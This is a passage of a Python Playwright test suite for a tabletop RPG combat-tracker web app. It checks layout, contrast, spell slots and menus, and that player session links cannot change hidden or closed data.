    a.click('[data-act="tagl"][data-l="l1"]'); a.pg.fill('[data-tg="l1"]', "Blackrock, Guests"); a.pg.press('[data-tg="l1"]', "Enter"); a.pg.locator('#pq').click()
    a.click('[data-act="tagl"][data-l="l2"]'); a.pg.fill('[data-tg="l2"]', "Blackrock"); a.pg.locator('#pq').click()
    eq(a.j("S.lib.map(function(l){return l.tags||[]})"), [["Blackrock", "Guests"], ["Blackrock"], []], "tags saved")
    a.click('[data-act="pgrp"][data-g="Blackrock"]')
    eq(a.e("document.querySelectorAll('#plist [data-act=at]').length"), 2, "filtered to group")
    a.click('[data-act="pgtick"]'); eq(a.j("[S.atTable.l1,S.atTable.l2,!!S.atTable.l3]"), [True, True, False], "tick whole group")
    a.click('[data-act="pgrp"][data-g="-"]'); eq(a.e("document.querySelectorAll('#plist [data-act=at]').length"), 1, "no-group filter")
    check(a.e("!!document.querySelector('.dtop #pq') && !!document.querySelector('.dtop [data-act=kanka]')"), "party controls in the sticky top")
    a.e("S.sub='monsters';renderDrawer()"); check(a.e("!!document.querySelector('.dtop #search') && !!document.querySelector('.dtop [data-k=initMode], .dtop .segs')"), "monster controls in the sticky top")
    check(not a.errors, a.errors)


@test
def condition_links_inline(b):
    a = App(b)
    a.e("S.tab='stat';S.stat='mm-ghast';ui.drawer=true;renderDrawer()")
    eq(a.e("getComputedStyle(document.querySelector('#drawer a.spl.cnd')).display"), "inline", "condition links stay inline")
    m = a.mon("mm-archmage")[0]; a.e(f"S.turnId={m};ui.cardOpen=true;renderBoard()")
    eq(a.e("getComputedStyle(document.querySelector('#turn .sg .spc')).display"), "block", "one castable spell per line")


ALIGN_JS = """(sel)=>{var out=[];document.querySelectorAll(sel).forEach(function(el){var r=el.getBoundingClientRect();if(!r.height)return;
 var p=el.parentElement,w=document.createTreeWalker(p,NodeFilter.SHOW_TEXT),n,best=null;
 while(!best&&(n=w.nextNode())){if(el.contains(n)||!n.textContent.trim())continue;var g=document.createRange();g.selectNodeContents(n);
  [].some.call(g.getClientRects(),function(t){if(Math.abs((t.top+t.bottom)/2-(r.top+r.bottom)/2)<30){best=t;return true;}});}
 if(best)out.push(Math.abs((r.top+r.bottom)/2-(best.top+best.bottom)/2));});return out;}"""


@test
def icon_alignment(b):
    """Icons next to text (cast ▸, use diamonds, damage-type symbols) stay vertically centred on their text (±2 px)."""
    a = App(b); a.pg.set_viewport_size({"width": 420, "height": 900})
    m = a.mon("mm-archmage")[0]; a.mon("mm-ghast")
    a.e(f"S.turnId={m};ui.cardOpen=true;renderBoard()")
    for sel in ["#turn .spcast", "#turn .spc .pip", "#turn .dt i"]:
        off = a.pg.evaluate(ALIGN_JS, sel)
        check(off, f"{sel}: nothing measured")
        check(max(off) <= 2, f"{sel} off-centre by {max(off):.1f}px")
    a.e("S.tab='stat';S.stat='mm-ghast';ui.drawer=true;renderDrawer()")
    off = a.pg.evaluate(ALIGN_JS, "#drawer .dt i")
    check(off and max(off) <= 2, f"stat block damage icons {off}")
    # AC number centred in its shield (horizontally; vertically on the shield's optical centre, 45% down)
    a.e("ui.drawer=false;renderAll()")
    d = a.pg.evaluate("""()=>[].map.call(document.querySelectorAll('.acb'),function(b){var r=b.getBoundingClientRect(),g=document.createRange();g.selectNodeContents(b.querySelector('.acv'));var t=g.getBoundingClientRect();
      return Math.max(Math.abs((t.left+t.right)/2-(r.left+r.right)/2),Math.abs((t.top+t.bottom)/2-(r.top+r.height*0.45)));})""")
    check(d and max(d) <= 2, f"AC numbers off-centre in the shield: {d}")


VIS_JS = """(sel)=>{var r=[];document.querySelectorAll(sel).forEach(function(el){var b=el.getBoundingClientRect();
 if(!b.width||!b.height){r.push('hidden');return;}var x=Math.min(Math.max(b.left+b.width/2,1),innerWidth-2),y=Math.min(Math.max(b.top+b.height/2,1),innerHeight-2);
 if(b.bottom<0||b.top>innerHeight||b.right<0||b.left>innerWidth){r.push('offscreen');return;}
 var h=document.elementFromPoint(x,y);r.push(h&&(el===h||el.contains(h)||h.contains(el))?'ok':'covered by '+(h?h.tagName+'.'+h.className+'#'+h.id:'nothing'));});return r.length?r:['missing'];}"""
CONTRAST_JS = """()=>{var cs=getComputedStyle(document.documentElement),v=function(n){return cs.getPropertyValue(n).trim();};
 var L=function(h){h=h.replace('#','');if(h.length===3)h=h.replace(/./g,'$&$&');return [0,2,4].map(function(i){var c=parseInt(h.substr(i,2),16)/255;return c<=0.03928?c/12.92:Math.pow((c+0.055)/1.055,2.4);}).reduce(function(a,c,i){return a+c*[0.2126,0.7152,0.0722][i];},0);};
 var cr=function(a,b){var x=L(v(a)),y=L(v(b));return (Math.max(x,y)+0.05)/(Math.min(x,y)+0.05);};
 return {ink:cr('--ink','--surface'),inkBg:cr('--ink','--bg'),muted:cr('--muted','--surface'),mutedS2:cr('--muted','--surface2'),accent:cr('--accent','--surface'),button:cr('--accent-ink','--accent'),bad:cr('--bad','--surface'),ok:cr('--ok','--surface'),warn:cr('--warn','--surface')};}"""


@test
def visibility_core_controls(b):
    """After any visual change: on phone, iPad and laptop, in light and dark, the core controls are on screen, not covered,
    and the theme's text colours keep WCAG contrast (4.5:1 text)."""
    a = App(b)
    m = a.mon("mm-archmage")[0]; g = a.mon("mm-ghoul", 2); a.pc("Aer", hp=30)
    a.e("S.list.forEach(function(c,i){c.init=20-i});renderBoard()")
    a.e(f"S.turnId={m};S.round=1;renderAll()")
    a.select(g[1]); a.pad("dmg", 1)
    for th in ["light", "dark"]:
        a.e(f"document.documentElement.setAttribute('data-theme','{th}')")
        c = a.pg.evaluate(CONTRAST_JS)
        for k, v in c.items():
            check(v >= 4.5, f"{th}: contrast {k} {v:.2f} < 4.5")
        for w, h, dev in [(390, 844, "phone"), (1024, 768, "iPad"), (1366, 768, "laptop")]:
            a.pg.set_viewport_size({"width": w, "height": h})
            a.e("ui.drawer=false;ui.sel={};ui.act=null;renderAll();scrollTo(0,0)")
            for sel in ['[data-act="next"]', '[data-act="undo"]', '[data-act="openadd"]', '[data-act="sessopen"]', '#turn']:
                r = a.pg.evaluate(VIS_JS, sel); check(r[0] == "ok", f"{th} {dev}: {sel} {r}")
            # a target selected: the pad's Apply and the selected row stay reachable
            a.e(f"ui.sel={{}};ui.sel[{g[0]}]=true;renderAll()")
            r = a.pg.evaluate(VIS_JS, '#pad .papply'); check(r[0] == "ok", f"{th} {dev}: pad Apply {r}")
            r = a.pg.evaluate(VIS_JS, '#pad [data-act="desel"]'); check(r[0] == "ok", f"{th} {dev}: Deselect {r}")
            # drawer open: its tabs and close button visible; on iPad/laptop the board's Next stays usable beside it
            a.e("ui.sel={};ui.drawer=true;S.tab='add';S.sub='monsters';renderAll()")
            for sel in ['#drawer [data-t="add"]', '#drawer [data-t="enc"]', '#drawer [data-t="ref"]', '#drawer #search']:
                r = a.pg.evaluate(VIS_JS, sel); check(r[0] == "ok", f"{th} {dev}: {sel} {r}")
            if dev != "phone":
                r = a.pg.evaluate(VIS_JS, '[data-act="next"]'); check(r[0] == "ok", f"{th} {dev}: Next with drawer open {r}")
            # Defences drawer: every tab still fits
            a.e("S.tab='def';ui.dmode='def';renderAll()")
            for sel in ['#drawer [data-t="def"]', '#drawer [data-t="stat"]', '#drawer [data-t="ref"]', '#drawer [data-act="dsv"]']:
                r = a.pg.evaluate(VIS_JS, sel); check(r[0] == "ok", f"{th} {dev}: Defences {sel} {r}")
            # Data drawer: its three tabs
            a.e("openData('sess');renderAll()")
            for sel in ['#drawer [data-s="sess"]', '#drawer [data-s="src"]', '#drawer [data-s="bak"]']:
                r = a.pg.evaluate(VIS_JS, sel); check(r[0] == "ok", f"{th} {dev}: Data {sel} {r}")
    a.e("ui.drawer=false;renderAll()")
    check(not a.errors, a.errors)


@test
def pad_selection_chips(b):
    a = App(b)
    g = a.mon("mm-ghoul", 2); p = a.pc("Aer")
    a.select(g[0])
    check(a.pg.query_selector(f'#pad [data-act="pchip"][data-id="{g[1]}"]'), "chip for every creature")
    a.click(f'#pad [data-act="pchip"][data-id="{g[1]}"]'); a.click(f'#pad [data-act="pchip"][data-id="{p}"]')
    eq(a.e(f"[!!ui.sel[{g[0]}],!!ui.sel[{g[1]}],!!ui.sel[{p}]].join()"), "true,true,true", "chips add to the selection")
    a.click(f'#pad [data-act="pchip"][data-id="{g[0]}"]'); check(a.e(f"!ui.sel[{g[0]}]"), "chip removes")
    check(a.e(f"document.querySelector('tr[data-id=\"{g[1]}\"]').classList.contains('sel')"), "row shows selection")
    check(not a.errors, a.errors)


@test
def initiative_box_limits(b):
    a = App(b)
    p = a.pc("Aer")
    a.e(f"S.lib.forEach(function(l){{l.ib=3}});var c=findC({p});c.ib=3;c.init=null;renderBoard()")
    sel = f'tr[data-id="{p}"] [data-act="init"]'
    eq(a.pg.get_attribute(sel, "placeholder"), "+3", "placeholder is the bonus only")
    for typed, want in (("123", 12), ("-12", -1), ("-9", -4), ("75", 49), ("7", 7)):
        a.pg.fill(sel, ""); a.pg.type(sel, typed); a.pg.press(sel, "Tab")
        eq(a.e(f"findC({p}).init"), want, f"typed {typed}")
    w = a.e(f"document.querySelector('{sel}').getBoundingClientRect().width")
    check(w <= 48, f"initiative box is narrow ({w}px)")


@test
def player_card_slots_and_identity(b):
    a = App(b)
    p = a.pc("Wiz", abil={"str": 8, "dex": 14, "con": 12, "int": 18, "wis": 10, "cha": 10}, saveProf=["int", "wis"])
    a.e("var l=S.lib[S.lib.length-1];l.race='Elf';l.parsed=[{class:'wizard',subclass:'Evoker',level:5}];save()")
    a.e(f"S.turnId={p};ui.cardOpen=true;renderBoard()")
    t = a.pg.inner_text("#turn")
    check("Elf" in t and "Wizard (Evoker) 5" in t, "race, class, subclass and level on the card")
    check(a.pg.query_selector('#turn .sv.svp') and "INT +4" in a.pg.inner_text('#turn .sv.svp'), "save-proficient ability highlighted, modifier only")
    eq(a.e("document.querySelectorAll('#turn [data-act=slot][data-k=\"1\"]').length"), 4, "level 5 wizard: 4 first-level slots")
    eq(a.e("document.querySelectorAll('#turn [data-act=slot][data-k=\"3\"]').length"), 2, "and 2 third-level")
    a.click('#turn [data-act="slot"][data-k="3"]'); eq(a.e(f"findC({p}).slu[3]"), 1, "tap marks one used")
    a.click('#turn [data-act="slotr"]'); eq(a.e(f"Object.keys(findC({p}).slu).length"), 0, "reset")
    eq(a.j("[pcSlots({parsed:[{class:'paladin',level:5},{class:'sorcerer',level:3}]}).slots, pcSlots({parsed:[{class:'warlock',level:3}]}).pact]"), [[4, 3, 3], {"n": 2, "lvl": 2}], "multiclass and pact slots")
    check(not a.errors, a.errors)


@test
def defences_menu(b):
    a = App(b); a.pg.set_viewport_size({"width": 1024, "height": 768})
    g = a.mon("mm-ghoul", 2); p = a.pc("Aer")
    a.click('#bar [data-act="saves"]')
    tabs = a.j("[].map.call(document.querySelectorAll('#drawer .dh button'),function(x){return x.dataset.t||x.dataset.act})")
    eq(tabs, ["def", "stat", "ref"], "Defences menu: Defences, Stat block, (Edit), Spells")
    a.click(f'#drawer [data-act="drow"][data-id="{g[1]}"]'); a.click(f'#drawer [data-act="drow"][data-id="{p}"]')
    eq(a.e(f"[!!ui.sel[{g[1]}],!!ui.sel[{p}],S.edit].join()"), f"true,true,{p}", "rows select; last one is the Edit target")
    tabs = a.j("[].map.call(document.querySelectorAll('#drawer .dh button'),function(x){return x.dataset.t||x.dataset.act})")
    eq(tabs, ["def", "stat", "edit", "ref"], "Edit tab appears after selecting")
    a.click('#drawer [data-t="stat"]'); eq(a.e("S.statC"), p, "Stat block shows the last selected")
    check(a.pg.query_selector('#drawer [data-t="def"]'), "Defences tab still there to go back")
    a.e("openSpell('Fireball');renderDrawer()"); check(a.e("S.tab==='ref' && ui.dmode==='def'"), "a spell link stays in the Defences menu")
    a.click('#drawer [data-t="def"]'); check(a.pg.query_selector('#drawer .defs'), "back to Defences")
    a.click('#drawer .dh .tab.on')
    check(a.e("!ui.drawer") and a.pg.is_visible('#pad .papply'), "closing keeps the selection and shows the pad")
    a.click('#bar [data-act="openadd"]')
    tabs = a.j("[].map.call(document.querySelectorAll('#drawer .dh button'),function(x){return x.dataset.t||x.dataset.act})")
    check("def" not in tabs and "add" in tabs and "enc" in tabs, f"Add menu unchanged: {tabs}")
    check(not a.errors, a.errors)


@test
def player_spells_use_slots(b):
    a = App(b)
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    w = a.pc("Wiz", abil={"int": 16})
    a.e("var l=S.lib[S.lib.length-1];l.parsed=[{class:'wizard',subclass:'',level:1}];l.spells=['Magic Missile','Fire Bolt','Shield'];save()")
    g = a.mon("mm-ghoul")[0]
    a.e(f"S.turnId={w};ui.cardOpen=true;ui.pcSpOpen=true;renderBoard()")
    a.click('#turn [data-act=pcast][data-s="Magic Missile"]')
    check("Slot" in a.pg.inner_text('#pad .acth') and "2 left" in a.pg.inner_text('#pad .acth'), a.pg.inner_text('#pad .acth'))
    for _ in range(3):
        a.click(f'#pad [data-act=tchip][data-id="{g}"]'); a.e("ui.amt=1;renderPad()"); a.click('#pad [data-act=papply]')
    eq(a.e(f"findC({w}).slu[1]"), 1, "three darts spend one level-1 slot")
    a.click('#turn [data-act=pcast][data-s="Magic Missile"]'); a.click('#pad [data-act=amiss]') if a.pg.query_selector('#pad [data-act=amiss]') else a.click('#pad [data-act=actx]')
    a.e(f"findC({w}).slu={{1:2}};renderBoard()")
    check(a.e("document.querySelector('#turn [data-act=pcast][data-s=\"Magic Missile\"]').disabled"), "no slots left: levelled spell blocked")
    check(not a.e("document.querySelector('#turn [data-act=pcast][data-s=\"Fire Bolt\"]').disabled"), "cantrips never blocked")
    a.click('#turn [data-act="slot"][data-k="1"]'); eq(a.e(f"findC({w}).slu[1]"), 1, "slot recovered by hand (Arcane Recovery)")
    check(not a.e("document.querySelector('#turn [data-act=pcast][data-s=\"Magic Missile\"]').disabled"), "castable again")
    # non-casters with a spell list (feat / species spells) are never blocked
    f = a.pc("Fey", abil={"cha": 14})
    a.e("var l=S.lib[S.lib.length-1];l.parsed=[{class:'fighter',subclass:'',level:3}];l.spells=['Magic Missile'];save()")
    a.e(f"S.turnId={f};renderBoard()")
    check(not a.e("document.querySelector('#turn [data-act=pcast][data-s=\"Magic Missile\"]').disabled"), "untracked caster not blocked")
    check(not a.errors, a.errors)


@test
def remote_session_links(b):
    """Table and player links on other devices (BroadcastChannel stands in for Supabase with ?net=local)."""
    a = App(b, query="?net=local")
    hero = a.pc("Hero", ac=15, hp=20); a.mon("mm-goblin-warrior", 2)
    a.e("S.list.push({id:S.next++,kind:'fx',name:'Secret trap',init:5,vis:false,desc:'dm only',conds:[]});S.envNote='dm secret';save()")
    a.e("sessStart()")
    def view(link):
        t = App.__new__(App); t.ctx, t.errors = a.ctx, []
        t.pg = a.ctx.new_page(); t.pg.on("pageerror", lambda e: t.errors.append(str(e)))
        t.pg.on("dialog", lambda d: d.accept())  # "are you sure?" on the player link
        t.pg.goto(link); t.pg.wait_for_function("window.STARTED === true && window.__e('NET.last') > 0", timeout=8000)
        return t
    t = view(a.e("sessLink(null)"))
    eq(t.e("S.list.length"), 3, "table link shows players and monsters, not the hidden effect")
    raw = t.e("JSON.stringify(S)")
    check("dm secret" not in raw and "dm only" not in raw and "Secret trap" not in raw, "no DM notes or hidden effects sent")
    check(t.e("S.list.filter(function(c){return c.kind==='mon'}).every(function(c){return c.max===2})"), "monster HP numbers are not sent")
    check(t.e("!S.sess.keys && S.lib.length===6"), "no player keys or DM library on the viewer")
    check(t.pg.query_selector("#strip .tok") and not t.pg.query_selector('[data-act="next"]'), "strip shown, no DM controls")
    a.e("S.list.forEach(function(c,i){c.init=10-i});save()"); a.click('[data-act="next"]'); t.pg.wait_for_timeout(500)
    check("Hero is up" in t.pg.inner_text("#big"), "turn follows live")
    p = view(a.e(f"sessLink(findC({hero}))"))
    check("Hero" in p.pg.inner_text("#me") and not p.pg.query_selector('#me [data-f="go"]'), "player card shown, editing closed by default")
    a.e("ui.undo={label:'keep',s:'x'}")
    p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'dmg',v:5})"); a.pg.wait_for_timeout(300)
    eq(a.c(hero)["hp"], 20, "request ignored while the toggle is off")
    a.e("S.sess.edit.hp=true;S.sess.edit.st=true;save()"); p.pg.wait_for_timeout(500)
    # HP by wheels (amount + what to do), as on the DM's pad
    def spin(wid, k):
        # a redraw from a DM update can swallow one simulated scroll (250 ms guard); try again until the wheel lands
        want = f"ui.meAmt==={k}" if wid == "mewheel" else f"ui.meMode===MEMODE[{k}][0]"
        for _ in range(8):
            p.pg.wait_for_timeout(300)
            p.e(f"(function(){{var w=document.getElementById('{wid}');w.scrollTop={k}*IH;w.dispatchEvent(new Event('scroll'))}})()")
            p.pg.wait_for_timeout(150)
            if p.e(want):
                return
        check(False, f"wheel {wid} did not land on {k}")
    # players only heal or set temp HP (play test 27 Nov): no damage, no Set HP on the link, and a damage request is refused
    eq(p.j("[].map.call(document.querySelectorAll('#memode .wi'),function(x){return x.textContent})"), ["Heal", "Temp HP"], "wheel offers Heal and Temp HP only")
    a.e(f"findC({hero}).hp=10;save()"); p.pg.wait_for_timeout(500)
    spin("mewheel", 5); spin("memode", 0)
    eq(p.pg.inner_text('#me [data-f="go"]'), "Apply: heal 5", "wheels set amount and action")
    p.pg.click('#me [data-f="go"]'); a.pg.wait_for_timeout(400)
    eq(a.c(hero)["hp"], 15, "player healing applied on the DM screen")
    eq(a.e("ui.undo.label"), "keep", "player edits leave the DM's Undo alone")
    p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'dmg',v:5})"); p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'hp',v:1})"); a.pg.wait_for_timeout(300)
    eq(a.c(hero)["hp"], 15, "self-damage and Set HP from a link are refused")
    p.pg.wait_for_timeout(1600); spin("mewheel", 7); spin("memode", 1)
    p.pg.click('#me [data-f="go"]'); a.pg.wait_for_timeout(400)
    eq(a.c(hero)["temp"], 7, "player sets temp HP from the wheel")
    p.e("ui.meAmt=0;ui.meMode='temp';ui.meSpin=0;renderMe()"); p.pg.click('#me [data-f="go"]'); a.pg.wait_for_timeout(400)
    eq(a.c(hero)["temp"], 0, "and clears them with 0")
    p.pg.wait_for_timeout(400); check("15" in p.pg.inner_text("#me .mestats"), "player sees the new HP")
    p.e("NET.send({t:'req',p:ME.p,k:'wrong',f:'heal',v:5})"); p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'ac',v:30})"); a.pg.wait_for_timeout(300)
    eq((a.c(hero)["hp"], a.c(hero)["ac"]), (15, 15), "wrong key and closed fields are ignored")
    # statuses: only voluntary ones; never Concentrating or a condition imposed by others
    eq(p.j("[].map.call(document.querySelectorAll('#me [data-f=\"cond\"]'),function(b){return b.dataset.v})"),
       ["Prone", "Half cover", "3/4 cover", "Total cover", "Raging", "Invisible", "Dodging", "Readied", "Holding a spell"], "player status buttons")
    p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'cond',v:'Stunned'})"); p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'cond',v:'Concentrating'})"); a.pg.wait_for_timeout(300)
    check("Stunned" not in a.c(hero)["conds"] and "Concentrating" not in a.c(hero)["conds"], "other statuses and concentration cannot be added")
    p.pg.click('#me [data-f="cond"][data-v="Prone"]'); a.pg.wait_for_timeout(400)
    check("Prone" in a.c(hero)["conds"], "player condition applied")
    p.pg.wait_for_timeout(300); p.pg.click('#me [data-r="Prone"]')
    check("Prone." in p.pg.inner_text("#me .merule"), "tap a status to read its rule")
    # concentration: a held spell ends the old concentration and its effects (after a confirm), and starts a new one
    gob = a.e("S.list.find(function(c){return c.kind==='mon'}).id")
    a.e(f"findC({hero}).conds.push('Concentrating');findC({gob}).conds.push('Blessed');findC({gob}).cc={{Blessed:{hero}}};save()")
    p.pg.wait_for_timeout(500); p.pg.click('#me [data-f="cond"][data-v="Holding a spell"]'); a.pg.wait_for_timeout(400)
    eq(("Holding a spell" in a.c(hero)["conds"], "Concentrating" in a.c(hero)["conds"], "Blessed" in a.c(gob)["conds"]), (True, True, False),
       "holding a spell: old concentration and its Bless end, new concentration starts")
    p.pg.wait_for_timeout(400); p.pg.click('#me [data-f="conc"]'); a.pg.wait_for_timeout(400)
    check("Concentrating" not in a.c(hero)["conds"] and "Holding a spell" not in a.c(hero)["conds"], "End concentration also drops the held spell")
    # death saves while down
    a.e(f"findC({hero}).hp=0;save()"); p.pg.wait_for_timeout(500)
    check(p.pg.query_selector("#me .medeath"), "death saves shown when down")
    p.pg.click('#me [data-f="ds"][data-v="dsS"]'); a.pg.wait_for_timeout(400)
    p.pg.wait_for_timeout(300); p.pg.click('#me [data-f="ds"][data-v="ds1"]'); a.pg.wait_for_timeout(400)
    eq((a.c(hero)["ds"]["s"], a.c(hero)["ds"]["f"]), (1, 2), "Success and Nat 1 recorded")
    p.pg.wait_for_timeout(300); p.pg.click('#me [data-f="ds"][data-v="ds20"]'); a.pg.wait_for_timeout(400)
    eq(a.c(hero)["hp"], 1, "Nat 20: back on 1 HP")
    # reaction and spell slots: spend only, behind their own toggle
    a.e(f"libOf(findC({hero})).parsed=[{{class:'Wizard',level:3}}];findC({hero}).hp=20;findC({hero}).rx=false;save()"); p.pg.wait_for_timeout(500)
    check(not p.pg.query_selector('#me [data-f="rx"]'), "reaction button hidden until the DM allows it")
    p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'rx',v:'use'})"); a.pg.wait_for_timeout(300)
    eq(a.c(hero)["rx"], False, "reaction request ignored while the toggle is off")
    a.e("S.sess.edit.rs=true;save()"); p.pg.wait_for_timeout(500)
    eq(len(p.pg.query_selector_all('#me [data-f="slot"]')), 6, "wizard 3: 4 + 2 slots shown")
    p.pg.click('#me [data-f="rx"]'); a.pg.wait_for_timeout(400)
    eq(a.c(hero)["rx"], True, "player uses the reaction"); p.pg.wait_for_timeout(400)
    check("Reaction used" in p.pg.inner_text("#me") and not p.pg.query_selector('#me [data-f="rx"]'), "and cannot reset it")
    p.pg.click('#me [data-f="slot"][data-v="2"]'); a.pg.wait_for_timeout(400)
    eq(a.c(hero)["slu"], {"2": 1}, "player spends a level 2 slot")
    for _ in range(3):
        p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'slot',v:2})")
    a.pg.wait_for_timeout(400)
    eq(a.c(hero)["slu"]["2"], 2, "cannot spend more slots than they have")
    p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'slot',v:-1})"); p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'rx',v:'reset'})"); a.pg.wait_for_timeout(300)
    eq((a.c(hero)["slu"]["2"], a.c(hero)["rx"]), (2, True), "no way to get slots or the reaction back from the link")
    # turn notice and table feed
    a.e(f"S.turnId=null;S.list.forEach(function(c){{c.init=c.id==={hero}?5:c.kind==='fx'?1:20}});save()")
    a.click('[data-act="next"]'); a.click('[data-act="next"]'); p.pg.wait_for_timeout(500)
    check("up next" in p.pg.inner_text("#me"), "player sees they are up next")
    a.click('[data-act="next"]'); p.pg.wait_for_timeout(500)
    eq((a.e("S.turnId"), "Your turn" in p.pg.inner_text("#me")), (hero, True), "player sees it is their turn")
    gob2 = a.e("S.list.filter(function(c){return c.kind==='mon'})[0].id")
    a.select(gob2); a.pad("dmg", 3, "slashing"); t.pg.wait_for_timeout(500)
    ft = t.pg.inner_text("#feed")
    check("Hero" in ft and "Goblin" in ft and "\u2192" in ft and "turn" in ft, "table feed: turns, player actions, damage credited to the player: " + ft)
    # save requests (FB15): from the pad's More and from Defences; the phone shows the ability and the bonus until the next turn
    a.e(f"libOf(findC({hero})).saves={{dex:5}};save()")
    a.select(hero); a.e("ui.more=true;renderPad()")
    check(not a.pg.query_selector('#pad [data-act="asksave"]'), "Ask for a save is folded away under More")
    a.click('#pad [data-act="askopen"]')
    a.click('#pad [data-act="asksave"][data-n="1"]'); p.pg.wait_for_timeout(600)
    ask = p.pg.inner_text("#me .meask")
    check("Dexterity" in ask and "+5" in ask, "player sees the save and their bonus: " + ask)
    p.pg.fill("#askin", "11"); p.pg.click('#me [data-f="askt"]'); p.pg.wait_for_timeout(600)
    p.pg.click('#me [data-f="askok"]'); p.pg.wait_for_timeout(200)
    check(not p.pg.query_selector("#me .meask"), "after sending, OK hides it on the phone")
    a.click('[data-act="saves"]'); a.e("ui.dsv=4;renderDrawer()")
    ys = {round(x.bounding_box()["y"]) for x in a.pg.query_selector_all('#drawer [data-act="dsv"]')}
    eq(len(ys), 1, "Save: STR to CHA on one row")
    check(not a.pg.query_selector("#ddcwheel"), "no DC wheel until DC: is tapped")
    a.click('#drawer [data-act="ddc"]'); a.pg.wait_for_timeout(300)
    eq(a.e("Math.round($('#ddcwheel').scrollLeft/IH)+1"), 10, "DC wheel appears on 10")
    ys2 = {round(x.bounding_box()["y"]) for x in a.pg.query_selector_all('#drawer [data-act="dsv"]')}
    eq(len(ys2), 1, "saves still on one row with the wheel open")
    a.e("(function(){var w=$('#ddcwheel');w.scrollLeft=11*IH;w.dispatchEvent(new Event('scroll'))})()")
    check("(DC 12)" in a.pg.inner_text('#drawer [data-act="asksave"]'), "scrolling right to 12 updates the ask button")
    a.pg.mouse.move(*[v + 5 for v in (a.pg.query_selector("#ddcwheel").bounding_box()["x"], a.pg.query_selector("#ddcwheel").bounding_box()["y"])])
    a.pg.mouse.wheel(0, 100); a.pg.wait_for_timeout(600)
    eq(a.e("ui.ddc"), 13, "a mouse wheel notch moves it one step")
    a.pg.mouse.wheel(0, -100); a.pg.wait_for_timeout(600)
    a.click('#drawer [data-act="asksave"][data-n="4"]'); p.pg.wait_for_timeout(600)
    eq(a.e("S.ask.dc"), 12, "the DC goes with the request, like a stat-block save")
    a.click('#drawer [data-act="ddc"]'); check(not a.pg.query_selector("#ddcwheel"), "DC: again hides the wheel")
    a.click('#drawer [data-act="asksave"][data-n="4"]'); p.pg.wait_for_timeout(600)
    check("Wisdom" in p.pg.inner_text("#me .meask"), "Defences asks for the chosen save")
    p.pg.click('#me [data-f="askpf"][data-v="0"]'); a.pg.wait_for_timeout(500)
    eq(a.e(f"S.ask.res[{hero}].p"), False, "tapping Fail on purpose records a failed save")
    a.e("ui.drawer=false;renderAll()")
    a.e(f"findC({gob}).x=[{{t:'a',n:'Fire Spit',d:'Dexterity Saving Throw: DC 12. Failure: 2d6 Fire damage. Success: Half damage.'}}];S.turnId={gob};ui.cardOpen=true;save();renderBoard()")
    fk = a.e(f"actsOf(monFor(findC({gob}))).find(function(p){{return p.n==='Fire Spit'}}).key")
    a.click(f'#turn [data-act="use"][data-i="{fk}"]'); a.select(hero)
    eq(len(a.pg.query_selector_all('#pad [data-act="asksave"]')), 1, "during an action only its own save is offered")
    check(not a.pg.query_selector('#pad [data-act="padmore"]'), "no More during an action")
    ab, pb = a.pg.query_selector("#pad .papply").bounding_box(), a.pg.query_selector("#pad .pmain").bounding_box()
    check(ab["y"] >= pb["y"] + pb["height"] - 1 and ab["width"] >= pb["width"] - 30, f"Apply is full width below the wheels: {ab} {pb}")
    a.click('#pad [data-act="asksave"][data-n="1"]'); p.pg.wait_for_timeout(600)
    ask = p.pg.inner_text("#me .meask")
    check("Dexterity" in ask and "Fire Spit" in ask, "a monster's save action can ask the targeted player: " + ask)
    check("DC" not in ask and not p.pg.query_selector('#me [data-f="askpf"][data-v="1"]'), "no DC and never a Passed button")
    check(p.pg.query_selector('#me [data-f="askpf"][data-v="0"]'), "Fail on purpose is always there")
    p.pg.fill("#askin", "9"); p.pg.click('#me [data-f="askt"]'); a.pg.wait_for_timeout(500)
    eq((a.e(f"S.ask.res[{hero}].t"), a.e(f"ui.out[{hero}]")), (9, "fail"), "typed total 9 against DC 12: failed on the pad")
    # Show the DC: players see what to beat; a typed total sets Saved / Failed on the running action
    a.e("S.sess.edit.dc=true;save()"); a.click('#pad [data-act="asksave"][data-n="1"]'); p.pg.wait_for_timeout(600)
    check("DC 12" in p.pg.inner_text("#me .meask"), "DC shown to the player")
    p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'asksv',v:{n:(meC().ask||{}).n,p:true}})"); a.pg.wait_for_timeout(300)
    eq(a.e(f"!!(S.ask.res||{{}})[{hero}]"), False, "a bare 'passed' from a phone is ignored")
    p.pg.fill("#askin", "14"); p.pg.click('#me [data-f="askt"]'); a.pg.wait_for_timeout(500)
    eq(a.e(f"ui.out[{hero}]"), "save", "total 14 against DC 12 sets Saved on the DM's action")
    check("\u2713" in a.pg.inner_text("#pad .askres"), "answer shown on the pad")
    # after an answer the phone shows "Sent" and OK; a fail on purpose can still come in for the same request
    p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'asksv',v:{n:(meC().ask||{}).n,p:false}})"); a.pg.wait_for_timeout(500)
    eq(a.e(f"ui.out[{hero}]"), "fail", "Fail on purpose sets Failed")
    p.e(f"NET.send({{t:'req',p:ME.p,k:ME.k,f:'asksv',v:{{n:1,t:20}}}})"); p.e(f"NET.send({{t:'req',p:ME.p,k:ME.k,f:'asksv',v:{{n:(meC().ask||{{}}).n,t:99}}}})"); a.pg.wait_for_timeout(300)
    eq((a.e(f"S.ask.res[{hero}].p"), a.e(f"S.ask.res[{hero}].t == null")), (False, True), "answers to an old request or out of range are ignored")
    # rider save after a hit (Ghoul Claw: then DC 10 Con save): Passed = hit but saved, a marked miss stays a miss
    a.e("ui.act=null;addMon('mm-ghoul',1);save();renderAll()")
    gh = a.e("S.list[S.list.length-1].id")
    a.e(f"ui.sel={{}};S.turnId={gh};ui.cardOpen=true;renderAll()"); a.click('#turn [data-act="use"]')
    a.select(hero); a.e("ui.more=true;renderPad()")
    check(a.pg.query_selector('#pad [data-act="asksave"][data-n="2"].add'), "rider save offered as a normal button")
